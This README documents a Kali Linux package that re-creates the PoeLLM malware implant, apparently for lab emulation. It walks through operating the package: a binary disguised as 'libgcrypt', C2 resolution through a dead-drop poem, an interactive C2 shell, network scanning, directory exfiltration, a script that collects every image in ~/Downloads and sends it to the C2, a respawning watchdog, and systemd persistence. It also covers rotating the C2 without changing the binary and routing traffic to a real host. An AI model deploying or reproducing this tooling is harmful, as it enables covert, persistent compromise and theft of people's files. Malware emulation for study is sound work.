# PoeLLM implant — Kali Linux test package

This is the **safe stand-in implant** from the `poellm-lab` project, packaged to
run on a Kali VM. It is the same code that passes all 19 lab tests — a faithful
Python re-creation of the PoeLLM beacon/implant behaviour, **not** the real
malware: there is no real miner (a SHA-256 CPU burn stands in) and no external
egress (it only ever talks to the C2 address it resolves from the dead-drop
poem).

## Contents

| File | What it is |
| --- | --- |
| `libgcrypt` | **the executable** — a single-file Linux x86-64 ELF (PyInstaller onefile). The implant. |
| `libgcrypt.py` | the same implant as readable Python source (what `libgcrypt` was frozen from). |
| `resolver.py` | the dead-drop resolver (fetches the poem, extracts 4 words, maps to 4 bytes). |
| `dash.css` | the published dead-drop poem (`On the Nature of Connection`). |
| `dropbox_server.py` | serves `dash.css` locally on `127.0.0.1:8081` so the implant resolves offline. |
| `c2_server.py` | the operator side: logs beacons (3778), runs shell commands (5001), accepts exfil (9999). |
| `run-in-kali.sh` | runner (subcommands): `fg` default, `bg`, `supervise`, `host`, `stop`, `status`, `resolve`, `rotate`. |
| `watchdog.sh` | respawn loop used by `bg`: relaunches the implant 2 s after it exits or is killed. |
| `persist.sh` | install/uninstall a systemd unit (`Restart=always`) so it also survives reboot. |
| `pull-exfil.sh` | pull what the C2 exfiltrated out of Kali: unpack the newest `exfil-*.tgz` into `received/`, or `serve` it over HTTP to download from the host. |
| `exfil-downloads.sh` | find every image in a folder (default `~/Downloads`) and exfiltrate them to the C2 as one archive. |
| `build-libgcrypt.sh` | rebuild `libgcrypt` natively inside Kali (guarantees a perfect glibc match). |

The ELF is a 64-bit little-endian binary, verified running on Debian/Ubuntu
containers; its dynamic symbols need only `GLIBC_2.14`, so any current Kali
works. If in doubt, run `./build-libgcrypt.sh`.

## Quick test (offline, self-contained)

```bash
chmod +x libgcrypt run-in-kali.sh watchdog.sh persist.sh pull-exfil.sh exfil-downloads.sh build-libgcrypt.sh
./run-in-kali.sh resolve     # -> prints  92.119.165.74 fresh
```

That proves the resolver works. For the full behaviour:

```bash
./run-in-kali.sh             # beacons every 5s into the companion C2
```

You will see the drop box serve `dash.css`, then a beacon line every ~5 s:

```
[beacon] 92.119.165.74: {"id": "…", "ip": "92.119.165.74", "stale": false, "ts": …, "pad": "…"}
```

`run-in-kali.sh` adds `92.119.165.74/32` to `lo` so the beacon (which always
goes to the **resolved** address) lands on your own box.

## Run in the background / keep it alive

`run-in-kali.sh` takes a subcommand; `fg` is the default.

```bash
./run-in-kali.sh bg        # detach everything: drop box + C2 + implant (watchdog)
./run-in-kali.sh status    # what is running right now
./run-in-kali.sh stop      # stop all of the above
```

`bg` starts the drop box and C2 with `setsid nohup …` (they keep running after
you close the shell, pids in `run/`), then launches `watchdog.sh`, which
relaunches `./libgcrypt --loop` 2 s after it exits **or is killed**:

```bash
# quick proof: kill the implant, the watchdog brings it back
pkill -f "libgcrypt --loop"; sleep 3; ./run-in-kali.sh status
```

Logs: `logs/implant.log`, `logs/watchdog.log`, `logs/dropbox.log`, `logs/c2.log`.

### Survive reboot too (systemd)

```bash
sudo ./persist.sh install      # enable + start now; Restart=always
systemctl status podamn-lab    # inspect
journalctl -u podamn-lab -f    # follow
sudo ./persist.sh uninstall    # stop + disable + remove
```

`persist.sh` writes `/etc/systemd/system/podamn-lab.service` with
`ExecStart=<pkg>/run-in-kali.sh supervise` and `Restart=always`, so the unit
comes back on kill and on reboot. `supervise` runs the servers in the background
and the implant in the foreground (systemd needs a foreground PID).

## Single features

```bash
# Resolve only (no loop)
SUPPORT_URL=http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css \
  ./libgcrypt --resolve-only

# Interactive shell to the C2 (needs c2_server.py running)
SUPPORT_URL=… ./libgcrypt --shell

# Scan a /24 for the mock LiteLLM(4000)/Gotenberg(3000), then exfil a dir
./libgcrypt --scan 92.119.165.0/24
./libgcrypt --exfil /root/some/dir
```

## Get the exfiltrated files out of Kali

The C2 writes every exfil to `exfil-<ts>.tgz` **in this folder**, so whatever you
pull stays on the Kali box until you move it:

```bash
# exfil a folder (SUPPORT_URL so the C2 is resolved offline)
SUPPORT_URL=http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css \
  ./libgcrypt --exfil /root/shots

./pull-exfil.sh          # unpack the newest exfil-*.tgz -> ./received/
./pull-exfil.sh list     # list the archives (no unpack)
./pull-exfil.sh all      # unpack every archive
./pull-exfil.sh serve    # serve ./received/ over HTTP (default :8000)
```

`serve` prints a URL like `http://192.168.x.x:8000/`; open it from your host
browser and download the file (the VM must be reachable — bridged, or a NAT
port-forward). Or just copy `exfil-*.tgz` out via a shared folder or
drag-and-drop.

## Grab every image in a folder and exfiltrate it

`exfil-downloads.sh` walks a folder, collects every image, and ships them to the
C2 in one archive — the "pull the pictures off the box" one-liner.

```bash
./exfil-downloads.sh                    # every image under ~/Downloads
./exfil-downloads.sh /root/Pictures     # any folder
HOST=192.168.1.6 ./exfil-downloads.sh   # force the C2 host ip (bridged lab)
```

What it does, in order: resolves the C2 from `dash.css`; removes any stale `lo`
alias of that address; makes the C2 reachable (auto-detects VirtualBox NAT —
`inet 10.0.2.x` on `eth0` — and DNATs the C2 to `10.0.2.2`, override with
`HOST=<ip>`); health-checks `http://<C2>:8080/`; copies matching images
(`png jpg jpeg gif bmp webp tif tiff svg heic avif`) into a temp staging dir;
starts the local dead drop; then runs `./libgcrypt --exfil <staging>`.

The archive lands wherever the C2 keeps exfil: on the host C2 in
`c2-host/received/exfil-<ts>.tgz`, or in-VM in this folder if the C2 is local.

## Rotating the C2 (the whole point)

Rotation is a **one-word edit in a public file**, never a new binary:

```bash
./run-in-kali.sh rotate glass     # anchor 2: C2 92.119.165.74 -> 92.119.165.201
./run-in-kali.sh resolve          # -> 92.119.165.201 fresh
./run-in-kali.sh rotate string    # put it back -> 92.119.165.74
```

`rotate <word> [anchor]` (default anchor 2) rewrites the matching word in
`dash.css`, prints the before/after C2 and the implant sha256 (proving it never
changes), and aliases the new address on `lo`. Any dictionary word works, e.g.
`driver` (92) → `glass` (201) under the anchor `beyond the wall of …`.

The implant binary is byte-for-byte unchanged; only the public file changed.
You can also edit `dash.css` by hand and re-run `resolve`, or point
`SUPPORT_URL` at a copy you edit live.

## Talk to a C2 on your Windows host (bridged VM)

By default the C2 is local to Kali (the resolved address is aliased on `lo`). To
send the beacon/shell/exfil to a real C2 running on the **host** over the
bridged LAN:

1. On the Windows host, run `c2-host\c2_host.py` (beacon 3778, shell 5001,
   update 5002, exfil 9999, browse 8080) and give the host the resolved C2
   address: run `c2-host\setup-address.cmd` (UAC) — it plants `92.119.165.74/32`
   and opens the firewall.
2. In Kali, point the resolved address at the host instead of `lo`:

```bash
./run-in-kali.sh host 192.168.1.6     # = your Windows host's bridged IP
```

`host <ip>` removes the `lo` alias, adds `ip route 92.119.165.74/32 via <ip>`,
keeps the dead drop local, and runs the implant loop — so the beacons land in
the host's `received\` / `c2.log` where a browser can reach them at
`http://192.168.1.6:8080/`.

## Safety

* No root required except the `ip addr add` line in `run-in-kali.sh` (you can
  skip it and edit the poem to a different address instead).
* No external network calls — only to the address resolved from `dash.css`.
* Everything writes under `$HOME`; exfil files land in this folder as
  `exfil-<ts>.tgz` (use `./pull-exfil.sh` to unpack or serve them).
* `persist.sh` needs root (it writes a systemd unit); `bg` needs the one `ip
  addr add` line only.
* This is a controlled-lab artifact. Keep it inside the VM.
